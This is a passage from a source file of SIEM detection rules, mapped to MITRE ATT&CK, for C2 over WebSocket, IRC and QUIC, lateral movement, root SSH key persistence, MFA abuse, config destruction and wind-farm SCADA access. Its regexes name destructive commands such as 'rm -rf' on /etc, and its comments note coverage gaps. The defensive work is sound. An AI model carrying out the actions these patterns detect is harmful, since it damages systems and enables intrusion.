    description: "Detects use of local administrator accounts across multiple hosts for lateral movement.",
    ruleType: "threshold",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(local.*admin.*remote.*multiple.*hosts|.\\/Administrator.*lateral|local.*account.*remote.*SMB.*lateral|built-in.*admin.*remote.*exec.*multiple|local.*admin.*reuse.*lateral)" },
    ],
    ruleLogic: { threshold: 3, groupBy: "user", uniqueField: "dst_host" },
    timeWindowMinutes: 30,
    outputSeverity: "high",
    outputCategory: "Lateral Movement",
    alertTitle: "Local Admin Account Used for Lateral Movement",
    mitreTactics: ["TA0008"],
    mitreTechniqueIds: ["T1078.003"],
  },

  // ── Sub-technique Deep Dive - T1071 Application Layer Protocol ───────────
  {
    name: "C2 Communication via WebSocket",
    description: "Detects C2 communication using WebSocket protocol for persistent connections.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten. The old chain wanted "WebSocket .* C2 .* persistent" on one
      // line and could not fire. What a proxy or a Zeek log writes is the HTTP
      // upgrade handshake itself -- Connection: Upgrade with Upgrade:
      // websocket, or a ws:// and wss:// scheme -- and the discriminator is the
      // same one that makes the cloud-carrier rules work: which client asked. A
      // browser opens WebSockets constantly and sends a browser user-agent;
      // python-websockets, websocket-client, Go-http-client and a PowerShell
      // ClientWebSocket do not. A WebSocket is attractive to an operator
      // precisely because it is one long-lived connection carrying
      // bidirectional traffic that no beacon-interval analysis will find.
      { field: "message", operator: "regex", value: "(?i)((Upgrade[\\s:=]{1,3}websocket|Sec-WebSocket-Key|\\bwss?://)[^\\n]{0,140}(python-websockets|websocket-client|Go-http-client|ClientWebSocket|\\bpowershell|\\bWinHttp|curl/|python-requests)|(python-websockets|websocket-client|ClientWebSocket|\\bpowershell)[^\\n]{0,120}(Upgrade[\\s:=]{1,3}websocket|Sec-WebSocket-Key|\\bwss?://)|websocket[^\\n]{0,30}(\\bC2\\b|beacon|reverse[\\s_-]?shell|command[\\s_-]?channel))" },
    ],
    ruleLogic: { threshold: 3, groupBy: "src_ip" },
    timeWindowMinutes: 10,
    outputSeverity: "high",
    outputCategory: "Command and Control",
    alertTitle: "C2 Communication via WebSocket Protocol",
    mitreTactics: ["TA0011"],
    mitreTechniqueIds: ["T1071.001"],
  },
  {
    name: "C2 via IRC Protocol",
    description: "Detects botnet C2 communication using Internet Relay Chat (IRC) protocol.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten. IRC is the oldest command channel there is and it is still
      // in use, mostly by commodity botnets whose builders never changed. The
      // old chain asked for "IRC .* bot .* C2 .* command" and matched nothing;
      // the protocol itself is trivially readable because it is plain text with
      // a fixed command vocabulary. NICK, JOIN, PRIVMSG and USER at the start
      // of a line ARE the protocol, and the ports are conventional -- 6667
      // plaintext, 6697 over TLS, 6660 to 6669 for the rest. On a corporate
      // network none of that is ambiguous: nothing legitimate speaks IRC any
      // more, which is what makes an old protocol a good detection rather than
      // a stale one. Two of the four IRC commands came back OUT after the
      // false-positive bench caught them: NICK is a personal name, and `USER
      // <word> <digit>` matched an ordinary sshd disconnect. The reason is
      // worth recording for whoever writes the next rule -- a condition on the
      // message field is evaluated against a HAYSTACK wider than the message,
      // so the application name and the port number sit next to the word user
      // and form an IRC command that was never there. PRIVMSG and JOIN keep
      // their channel sigil, # or &, which nothing else in a log puts after
      // those words. Both are written with bounded quantifiers: the shape gate
      // refused the first attempt for using \\s+ and \\S{1,30} next to each
      // other, which is the pattern catastrophic backtracking is built from,
      // and a refused condition is dropped silently at runtime.
      { field: "message", operator: "regex", value: "(?i)(\\bPRIVMSG[\\s_]{1,3}[#&][^\\n]{0,40}:|\\bJOIN[\\s_]{1,3}[#&][^\\s\\n]{1,30}|\\b(dst|dest|destination)?[\\s_]?port[\\s_=:-]{1,3}(6667|6697|666[0-9])\\b|\\b(6667|6697)/tcp\\b|\\bIRC\\b[^\\n]{0,40}(botnet|\\bC2\\b|command[\\s_-]?(and[\\s_-]?)?control|bot[\\s_-]?(net|master|command))|(botnet|malware)[^\\n]{0,30}\\bIRC\\b)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Command and Control",
    alertTitle: "IRC Botnet C2 Communication Detected",
    mitreTactics: ["TA0011"],
    mitreTechniqueIds: ["T1071"],
  },
  {
    name: "C2 via QUIC Protocol",
    description: "Detects C2 communication using the QUIC protocol over UDP/443.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(QUIC.*protocol.*C2|UDP.*443.*QUIC.*malware|QUIC.*covert.*channel|HTTP3.*C2.*detect|QUIC.*beacon.*detect)" },
    ],
    ruleLogic: { threshold: 3, groupBy: "src_ip" },
    timeWindowMinutes: 10,
    outputSeverity: "medium",
    outputCategory: "Command and Control",
    alertTitle: "C2 Communication via QUIC/HTTP3 Protocol",
    mitreTactics: ["TA0011"],
    mitreTechniqueIds: ["T1071"],
  },

  // ── Sub-technique Deep Dive - T1098 Account Manipulation ─────────────────
  {
    name: "SSH Authorized Keys Added to Root",
    description: "Detects addition of SSH authorized keys to root or privileged accounts.",
    ruleType: "pattern_match",
    conditions: [
      // The name says root and the severity is critical, but the pattern
      // matched an append to ANY user's authorized_keys — so a developer adding
      // their own laptop key paged someone at critical. Now actually scoped to
      // root: the /root path, or an authorized_keys write carried by a root
      // uid/user field. Non-root key additions are covered at high by `SSH
      // Authorized Keys Modified`.
      { field: "message", operator: "regex", value: "(?i)(/root/\\.ssh/authori[sz]ed_keys|authori[sz]ed_keys[^\\n]{0,80}(?:\\buid=0\\b|\\beuid=0\\b|\\buser=[\"']?root\\b|\\bowner[=:\\s]{1,3}root\\b)|(?:\\buid=0\\b|\\beuid=0\\b|\\buser=[\"']?root\\b)[^\\n]{0,80}authori[sz]ed_keys|\\bchown\\s+root[^\\n]{0,60}authori[sz]ed_keys|authori[sz]ed_keys[^\\n]{0,40}\\bchown[^\\n]{0,20}\\broot\\b)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Persistence",
    alertTitle: "SSH Authorized Key Added to Root Account",
    mitreTactics: ["TA0003"],
    mitreTechniqueIds: ["T1098.004"],
  },
  // NOT A RULE: "Additional Cloud Credentials Added to Identity" was WITHDRAWN
  // in 2.1312.0 as a measured duplicate. Four real credential-addition records
  // were probed against the whole library — an Entra `Update application –
  // Certificates and secrets management`, an Entra `Add service principal
  // credentials`, an AWS `CreateAccessKey`, and a GCP
  // `CreateServiceAccountKey` — and this rule fired on NONE of them, while four
  // other rules fired on all four: `Service Principal / App Registration
  // Abuse`, `AWS IAM Access Key Created`, `AWS Access Key Created`,
  // `GCP Service Account Key Exfiltration` and `GCP IAM Service Account Key
  // Created`.
  //
  // Its five branches each required the log to name the cloud AND narrate the
  // action (`AWS.*IAM.*new.*access.*key.*add`, `cloud.*user.*additional
  // .*credential`). CloudTrail writes an eventName; Entra writes an
  // operationName. Neither writes a sentence. See RETIRED_RULE_NAMES.
  {
    name: "Device Registration for MFA Bypass",
    description: "Detects attacker registering new MFA device to bypass authentication.",
    ruleType: "pattern_match",
    conditions: [
      // Nobody logs "suspicious". Entra writes an activityDisplayName, Okta an
      // eventType, and this rule read neither — so an attacker planting their own
      // authenticator on a stolen account produced no alert at all.
      //
      // It is also NOT enough to match the registration event: a user enrolling
      // their own MFA is a new starter, and a rule that fires on that is noise
      // every Monday. What is not routine is an ADMIN registering a method on
      // somebody else's account, or every existing factor being reset at once —
      // the help-desk-social-engineering path into an account. Those are what
      // this now matches, and "User registered security info" stays quiet.
      //
      // The self-registration case is a real technique this rule does NOT cover:
      // telling it from a new starter needs the sign-in that preceded it, which
      // is correlation state, not a pattern. Severity drops to high accordingly —
      // an admin resetting MFA is usually the help desk doing its job.
      { field: "message", operator: "regex", value: "(?i)(Admin\\s+(\\bregistered|\\bupdated)\\s+security\\s+info|Admin[^\\n]{0,20}(\\bregistered|\\breset)[^\\n]{0,20}(security\\s?info|\\bMFA|authentication\\s?method)|user\\.mfa\\.factor\\.reset_all|(\\breset|\\bclear)[^\\n]{0,15}all[^\\n]{0,15}(\\bMFA|factors?|authentication\\s?methods?)|StrongAuthenticationMethod[^\\n]{0,80}(\\badmin|initiatedBy)[^\\n]{0,120}(?:targetResources|\\btargetUser))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Persistence",
    alertTitle: "Suspicious MFA Device Registration",
    mitreTactics: ["TA0003"],
    mitreTechniqueIds: ["T1098.005"],
  },

  // ── Sub-technique Deep Dive - T1485/T1486 Data Destruction/Encryption ─────
  {
    name: "Configuration Data Destruction",
    description: "Detects deletion of critical configuration files that would disrupt services.",
    ruleType: "pattern_match",
    conditions: [
      // `(gpo|group policy object)[^\n]{0,40}(delet|unlink)` had no left
      // boundary on gpo, so it read the Delete inside a PowerShell permission
      // level: `Set-GPPermission -PermissionLevel GpoEditDeleteModifySecurity`
      // is GRANTING somebody edit rights, and this counted it toward a
      // destruction threshold. \bGPO\b does not match the Gpo in GpoEditDelete,
      // because the E that follows is a word character.
      { field: "message", operator: "regex", value: "(?i)((rm\\s{1,3}-rf?|shred|truncate|Remove-Item)[^\\n]{0,60}(\\/etc\\/|nginx\\.conf|httpd\\.conf|my\\.cnf|postgresql\\.conf|web\\.config|appsettings\\.json)|nametype=DELETE[^\\n]{0,80}\\/etc\\/|(\\bGPO\\b|group policy object)[^\\n]{0,40}(\\bdelet|\\bunlink)|(config|configuration)[^\\n]{0,30}(file|store|backup)[^\\n]{0,30}(delet|wip|destroy|truncat))" },
    ],
    ruleLogic: { threshold: 5, groupBy: "user" },
    timeWindowMinutes: 10,
    outputSeverity: "critical",
    outputCategory: "Impact",
    alertTitle: "Critical Configuration File Destruction",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1485"],
  },

  // ── Industry Vertical - Energy Sector ────────────────────────────────────
  {
    name: "Wind Farm SCADA Unauthorized Access",
    description: "Detects unauthorized access to wind farm management and SCADA systems.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence, and given something a log can actually contain. A
      // SCADA record does not say "wind farm" -- the sector is context a human
      // supplies. What IS in the data is IEC 61400-25, the wind-turbine
      // communication standard, whose logical nodes are named WTUR, WROT, WNAC and
      // WGEN. A control write to one of those, judged unauthorised by the monitor,
      // is the finding; the turbine verbs beside them are the same thing in a
      // vendor's own words.
      { field: "message", operator: "regex", value: "(?i)((IEC[\\s_-]?61400|\\bWTUR\\b|\\bWROT\\b|\\bWNAC\\b|\\bWGEN\\b|\\bWCNV\\b|\\bWYAW\\b)[^\\n]{0,60}(setVal|ctlVal|Oper|command|write)[^\\n]{0,50}(unauthori[sz]ed|unexpected|denied|rogue)|(turbine|wind[\\s_-]?farm)[^\\n]{0,50}(curtail|\\byaw\\b|pitch|shutdown|derate)[^\\n]{0,40}(command|setpoint)[^\\n]{0,40}(unauthori[sz]ed|unexpected|not[\\s_-]in)|(wind[\\s_-]?farm|turbine)[^\\n]{0,40}(SCADA|controller)[^\\n]{0,40}(unauthori[sz]ed|rogue|unapproved))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Intrusion",
    alertTitle: "Wind Farm SCADA System Unauthorized Access",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T0855"],
  },
];
